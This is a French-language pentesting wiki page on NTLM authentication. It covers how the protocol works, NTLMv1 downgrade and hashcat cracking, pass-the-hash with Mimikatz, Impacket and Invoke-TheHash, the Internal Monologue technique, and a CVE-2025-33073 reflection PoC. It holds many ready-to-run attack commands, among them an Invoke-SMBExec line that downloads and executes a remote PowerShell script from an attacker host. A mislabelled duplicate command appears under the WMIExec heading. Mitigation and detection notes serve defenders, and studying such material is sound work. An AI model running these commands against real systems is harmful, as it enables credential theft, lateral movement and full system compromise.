# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Informations de base

Dans les environnements où **Windows XP et Server 2003** sont utilisés, les hachages LM (Lan Manager) sont employés, bien qu’il soit largement reconnu qu’ils peuvent être facilement compromis. Un hachage LM particulier, `AAD3B435B51404EEAAD3B435B51404EE`, indique que LM n’est pas utilisé et correspond au hachage d’une chaîne vide.

Par défaut, le protocole d’authentification **Kerberos** est la méthode principale utilisée. NTLM (NT LAN Manager) prend le relais dans certaines circonstances : en l’absence d’Active Directory, si le domaine n’existe pas, si Kerberos ne fonctionne pas en raison d’une configuration incorrecte, ou lorsque des connexions sont tentées à l’aide d’une adresse IP plutôt que d’un nom d’hôte valide.

La présence de l’en-tête **"NTLMSSP"** dans les paquets réseau signale un processus d’authentification NTLM.

La prise en charge des protocoles d’authentification — LM, NTLMv1 et NTLMv2 — est assurée par une DLL spécifique située dans `%windir%\Windows\System32\msv1\_0.dll`.

**Points clés** :

- Les hachages LM sont vulnérables et un hachage LM vide (`AAD3B435B51404EEAAD3B435B51404EE`) indique qu’il n’est pas utilisé.
- Kerberos est la méthode d’authentification par défaut ; NTLM n’est utilisé que dans certaines conditions.
- Les paquets d’authentification NTLM sont reconnaissables à leur en-tête "NTLMSSP".
- Les protocoles LM, NTLMv1 et NTLMv2 sont pris en charge par le fichier système `msv1\_0.dll`.

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM, NTLMv1 et NTLMv2

Vous pouvez vérifier et configurer le protocole qui sera utilisé :

### <span class="translation-source-anchor" id="gui"></span>Interface graphique

Exécutez _secpol.msc_ -> Stratégies locales -> Options de sécurité -> Sécurité réseau : niveau d’authentification LAN Manager. Il existe 6 niveaux (de 0 à 5).

![LM, NTLMv1 et NTLMv2 - Interface graphique : exécutez secpol.msc - Stratégies locales - Options de sécurité - Sécurité réseau : niveau d’authentification LAN Manager. Il existe 6 niveaux (de 0 à 5)](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>Registre

Cela définira le niveau 5 :

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

Valeurs possibles :

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>Schéma d’authentification de domaine NTLM de base

1. L’**utilisateur** saisit ses **identifiants**
2. La machine cliente **envoie une demande d’authentification** en transmettant le **nom de domaine** et le **nom d’utilisateur**
3. Le **serveur** envoie le **défi**
4. Le **client chiffre** le **défi** à l’aide du hachage du mot de passe comme clé et l’envoie en réponse
5. Le **serveur envoie** au **contrôleur de domaine** le **nom de domaine, le nom d’utilisateur, le défi et la réponse**. Si aucun Active Directory n’est **configuré** ou si le nom de domaine est celui du serveur, les identifiants sont **vérifiés localement**.
6. Le **contrôleur de domaine vérifie que tout est correct** et transmet les informations au serveur

Le **serveur** et le **contrôleur de domaine** peuvent établir un **canal sécurisé** via le serveur **Netlogon** , car le contrôleur de domaine connaît le mot de passe du serveur (il se trouve dans la base de données **NTDS.DIT** ).

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>Schéma d’authentification NTLM locale

L’authentification est identique à celle mentionnée **précédemment, mais** le **serveur** connaît le **hachage de l’utilisateur** qui tente de s’authentifier, dans le fichier **SAM** . Ainsi, au lieu de demander au contrôleur de domaine, le **serveur vérifie lui-même** si l’utilisateur peut s’authentifier.

### <span class="translation-source-anchor" id="ntlmv1-challenge"></span>Défi NTLMv1

La **longueur du défi est de 8 octets** et la **réponse fait 24 octets** .

Le **hachage NT (16 octets)** est divisé en **3 parties de 7 octets chacune** (7B + 7B + (2B+0x00\*5)) : la **dernière partie est complétée par des zéros**. Ensuite, le **défi** est **chiffré séparément** avec chaque partie et les octets chiffrés **obtenus** sont **concaténés**. Total : 8B + 8B + 8B = 24 octets.

**Problèmes** :

- Manque de **caractère aléatoire**
- Les 3 parties peuvent être **attaquées séparément** pour trouver le hachage NT
- **DES peut être cassé**
- La 3e clé est toujours composée de **5 zéros**.
- Pour un **même défi** , la **réponse** sera **identique**. Vous pouvez donc envoyer à la victime la chaîne « **défi** » "**1122334455667788**" et attaquer la réponse à l’aide de **tables arc-en-ciel précalculées**.

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>Attaque NTLMv1

La délégation sans contrainte est moins fréquente dans les environnements modernes, mais un **service Spouleur d’impression** accessible peut encore être exploité pour forcer l’authentification vers un tel hôte.

Vous pourriez exploiter certains identifiants/sessions dont vous disposez déjà dans l’AD pour **demander à l’imprimante de s’authentifier** auprès d’un **hôte sous votre contrôle**. Ensuite, avec `metasploit auxiliary/server/capture/smb` ou `responder`, vous pouvez **définir le défi d’authentification sur 1122334455667788**, intercepter la tentative d’authentification et, si elle a utilisé **NTLMv1** , vous pourrez **le casser**.\
Si vous utilisez `responder`, vous pouvez essayer d'**utiliser l'option `--lm`** pour tenter de **rétrograder** l'**authentification**.\
_Notez que pour cette technique, l'authentification doit être effectuée avec NTLMv1 (NTLMv2 ne convient pas)._

N'oubliez pas que l'imprimante utilisera le compte ordinateur lors de l'authentification, et que les comptes ordinateurs utilisent des **mots de passe longs et aléatoires** que vous ne pourrez **probablement pas casser** à l'aide de **dictionnaires** courants. Mais l'authentification **NTLMv1** **utilise DES** ([plus d'informations ici](#ntlmv1-challenge)), donc, en utilisant des services spécialement conçus pour casser DES, vous pourrez le casser (vous pouvez par exemple utiliser [https://crack.sh/](https://crack.sh) ou [https://ntlmv1.com/](https://ntlmv1.com)).

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>Attaque NTLMv1 avec Hashcat

NTLMv1 peut également être attaqué avec [NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi), qui convertit les messages NTLMv1 capturés en formats compatibles avec Hashcat.<sup>[[1]](#references)</sup>

La commande

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

afficherait ce qui suit :

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

Créez un fichier contenant :

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

Exécutez Hashcat (il est préférable de le distribuer avec un outil comme Hashtopolis), car cela prendrait sinon plusieurs jours.

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

Dans ce cas, nous connaissons le mot de passe : password. Nous allons donc tricher à des fins de démonstration :

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

Nous devons maintenant utiliser les utilitaires de Hashcat pour convertir les clés DES cassées en parties du hachage NTLM :

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

Enfin, la dernière partie :

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

Assemblez-les :

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### <span class="translation-source-anchor" id="ntlmv2-challenge"></span>Défi NTLMv2

La **longueur du défi est de 8 octets** et **2 réponses sont envoyées** : l'une fait **24 octets** et la longueur de l'**autre** est **variable**.

**La première réponse** est créée en chiffrant avec **HMAC_MD5** la **chaîne** composée du **client et du domaine** , et en utilisant comme **clé** le **hachage MD4** du **hachage NT**. Ensuite, le **résultat** sera utilisé comme **clé** pour chiffrer le **défi** avec **HMAC_MD5** . On y ajoute **un défi client de 8 octets**. Total : 24 o.

La **seconde réponse** est créée à partir de **plusieurs valeurs** (un nouveau défi client, un **horodatage** pour éviter les **attaques par rejeu**...)

Si vous disposez d'un **fichier PCAP contenant un échange d'authentification réussi**, extrayez le domaine, le nom d'utilisateur, le défi du serveur et la réponse NTLMv2, mettez la capture au format Hashcat et utilisez le mode `5600` pour tenter de retrouver le mot de passe. Le guide pratique archivé conserve la procédure d'extraction des champs des paquets, tandis que les exemples de Hashcat définissent le format actuellement accepté.<sup>[[2]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pass-the-hash"></span>Attaque par utilisation directe du hachage

**Une fois que vous avez le hachage de la victime**, vous pouvez l’utiliser pour **vous faire passer pour elle** .\
Vous devez utiliser un **outil** qui va **effectuer** l’**authentification NTLM à l’aide** de ce **hachage**, **ou** vous pouvez créer une nouvelle **sessionlogon** et **injecter** ce **hachage** dans **LSASS**, ainsi, à chaque **authentification NTLM effectuée**, ce **hachage sera utilisé.** C’est ce que fait la dernière option de mimikatz.

**N’oubliez pas que vous pouvez également effectuer des attaques Pass-the-Hash à l’aide de comptes d’ordinateur.**

### **Mimikatz**

**Doit être exécuté en tant qu’administrateur**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

Cela lance un processus sous l’utilisateur local actuel, tandis que LSASS associe les identifiants fournis à son ouverture de session réseau sortante. Vous pouvez alors accéder aux ressources réseau en tant qu’utilisateur indiqué, comme avec `runas /netonly`, sans connaître le mot de passe en clair.

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>Pass-the-Hash depuis Linux

Vous pouvez obtenir l’exécution de code sur des machines Windows à l’aide de Pass-the-Hash depuis Linux.\
[**Voir des exemples pratiques d’exécution de Pass-the-Hash avec Impacket PsExec.**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>Outils Impacket compilés pour Windows

Vous pouvez télécharger[ les binaires Impacket pour Windows ici](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries).

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe** (Dans ce cas, vous devez spécifier une commande ; cmd.exe et powershell.exe ne permettent pas d’obtenir un shell interactif)`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- Il existe plusieurs autres binaires Impacket…

### Invoke-TheHash

Vous pouvez obtenir les scripts PowerShell ici : [https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

Cette fonction combine les modes précédents. Vous pouvez indiquer **plusieurs hôtes**, exclure certaines cibles et choisir _SMBExec, WMIExec, SMBClient,_ ou _SMBEnum_. Si vous sélectionnez **SMBExec** ou **WMIExec** sans paramètre _**Command**_ , l’outil vérifie uniquement que vous disposez des autorisations suffisantes.

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### <span class="translation-source-anchor" id="evil-winrm-pass-the-hash"></span>[Evil-WinRM : réutilisation du hachage](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Éditeur d’identifiants Windows (WCE)

**Doit être exécuté en tant qu’administrateur**

Cet outil fait la même chose que mimikatz (modifie la mémoire LSASS).

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>Exécution manuelle à distance sous Windows avec un nom d’utilisateur et un mot de passe


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>Extraction d’identifiants depuis un hôte Windows

Pour en savoir plus, consultez [**Vol d’identifiants Windows**](../stealing-credentials/README.md).

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>Attaque Internal Monologue

L’attaque Internal Monologue est une technique furtive d’extraction d’identifiants qui permet à un attaquant de récupérer des hachages NTLM sur la machine d’une victime **sans interagir directement avec le processus LSASS**. Contrairement à Mimikatz, qui lit les hachages directement en mémoire et est souvent bloqué par les solutions de sécurité des terminaux ou Credential Guard, cette attaque exploite **des appels locaux au package d’authentification NTLM (MSV1_0) via l’interface SSPI (Security Support Provider Interface)**. L’attaquant **abaisse d’abord les paramètres NTLM** (par exemple, LMCompatibilityLevel, NTLMMinClientSec et RestrictSendingNTLMTraffic) afin d’autoriser NetNTLMv1. Il usurpe ensuite les jetons utilisateur existants obtenus à partir des processus en cours d’exécution et déclenche localement l’authentification NTLM pour générer des réponses NetNTLMv1 à l’aide d’un défi connu.<sup>[[4]](#references)</sup>

Après avoir capturé ces réponses NetNTLMv1, l’attaquant peut rapidement retrouver les hachages NTLM d’origine à l’aide de **tables arc-en-ciel pré-calculées**, ce qui permet de mener d’autres attaques Pass-the-Hash pour se déplacer latéralement. L’attaque Internal Monologue reste particulièrement furtive, car elle ne génère pas de trafic réseau, n’injecte pas de code et ne déclenche pas de vidage direct de la mémoire. Elle est donc plus difficile à détecter pour les défenseurs que les méthodes classiques comme Mimikatz.

Si NetNTLMv1 n’est pas accepté en raison de politiques de sécurité appliquées, l’attaquant risque de ne pas parvenir à récupérer une réponse NetNTLMv1.

Pour gérer ce cas, l’outil Internal Monologue a été mis à jour : il acquiert dynamiquement un jeton serveur à l’aide de `AcceptSecurityContext()` afin de pouvoir toujours **capturer les réponses NetNTLMv2** en cas d’échec de NetNTLMv1. Bien qu’il soit beaucoup plus difficile de casser NetNTLMv2, il peut tout de même permettre des attaques par relais ou des attaques par force brute hors ligne dans certains cas limités.

Le PoC se trouve dans **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)**.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>Relais NTLM et Responder

**Consultez ici un guide plus détaillé sur la manière de mener ces attaques :**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>Analyser les défis NTLM depuis une capture réseau

**Vous pouvez utiliser** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide)

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>NTLM et Kerberos *Reflection* via des SPN sérialisés (CVE-2025-33073)

Windows intègre plusieurs mécanismes d’atténuation visant à empêcher les attaques par *réflexion* , où une authentification NTLM (ou Kerberos) provenant d’un hôte est relayée vers ce **même** hôte afin d’obtenir des privilèges SYSTEM.  

Microsoft a neutralisé la plupart des chaînes d’attaque publiques avec MS08-068 (SMB→SMB), MS09-013 (HTTP→SMB), MS15-076 (DCOM→DCOM) et les correctifs ultérieurs, mais **CVE-2025-33073** montre que les protections peuvent toujours être contournées en exploitant la manière dont le **client SMB tronque les noms principaux de service (SPN)** contenant des informations de cible *marshalées* (sérialisées).<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-of-the-bug"></span>Résumé du problème
1. Un attaquant enregistre un **enregistrement DNS de type A** dont le libellé encode un SPN marshalé, par exemple
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. La victime est contrainte de s’authentifier auprès de ce nom d’hôte (PetitPotam, DFSCoerce, etc.).
3. Lorsque le client SMB transmet la chaîne cible `cifs/srv11UWhRCAAAAA…` à `lsasrv!LsapCheckMarshalledTargetInfo`, l’appel à `CredUnmarshalTargetInfo` **supprime** le blob sérialisé, et il ne reste que **`cifs/srv1`**.
4. `msv1_0!SspIsTargetLocalhost` (ou son équivalent Kerberos) considère alors que la cible est *localhost* , car la partie hôte raccourcie correspond au nom de l’ordinateur (`SRV1`).
5. Le serveur définit donc `NTLMSSP_NEGOTIATE_LOCAL_CALL` et injecte le **jeton d’accès SYSTEM de LSASS** dans le contexte (pour Kerberos, une clé de sous-session marquée SYSTEM est créée).
6. Relayer cette authentification avec `ntlmrelayx.py` **ou** `krbrelayx.py` confère des droits SYSTEM complets sur le même hôte.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>PoC rapide
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patch--mitigations"></span>Correctif et mesures d’atténuation
* Le correctif KB de **CVE-2025-33073** ajoute une vérification dans `mrxsmb.sys::SmbCeCreateSrvCall`, qui bloque toute connexion SMB dont la cible contient des informations marshalées (`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`).<sup>[[5]](#references)[[6]](#references)</sup>
* Imposez la **signature SMB** pour les destinations de relais SMB. Pour les autres destinations, vérifiez les exigences propres au protocole en matière de signature ou de protection étendue, ainsi que le niveau de correctifs ; la signature SMB ne suffit pas à déterminer si un relais WinRM sur HTTPS est possible.
* Surveillez les enregistrements DNS ressemblant à `*<base64>...*` et bloquez les vecteurs de coercition (PetitPotam, DFSCoerce, AuthIP...).

### <span class="translation-source-anchor" id="detection-ideas"></span>Pistes de détection
* Captures réseau contenant `NTLMSSP_NEGOTIATE_LOCAL_CALL` alors que l’adresse IP du client ≠ celle du serveur.
* Requête AP-REQ Kerberos contenant une clé de sous-session et un principal client identique au nom d’hôte.
* Connexions SYSTEM consignées dans les événements Windows 4624/4648, immédiatement suivies d’écritures SMB à distance depuis le même hôte.<sup>[[5]](#references)</sup>

Un nom DNS d’information de cible sérialisé peut également rediriger une authentification contrainte vers un attaquant afin de permettre un **relais interprotocoles** vers un point de terminaison d’inscription web AD CS. Il s’agit d’un résultat distinct de la réflexion sur le même hôte : les [conditions d’inscription ESC8](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8), les droits d’écriture DNS, un vecteur de coercition et le niveau de correctifs de la cible doivent être évalués indépendamment.

Pour la variante de réflexion locale de **mars 2026** , qui exploite les **ports SMB arbitraires** et la **réutilisation de connexions TCP** pour atteindre `NT AUTHORITY\SYSTEM`, voir :

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Références
- [1] [evilmog/ntlmv1-multi – Boîte à outils NTLMv1](https://github.com/evilmog/ntlmv1-multi)
- [2] [Exemples de hachages Hashcat – NetNTLMv2 (mode 5600)](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash – utilitaires PowerShell Pass The Hash](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [Attaque par monologue interne : récupérer des hachages NTLM sans toucher à LSASS](https://github.com/eladshamir/Internal-Monologue)
- [5] [La réflexion NTLM est morte, vive la réflexion NTLM!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [Casser un hachage NTLMv2 – 801Labs (Internet Archive)](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
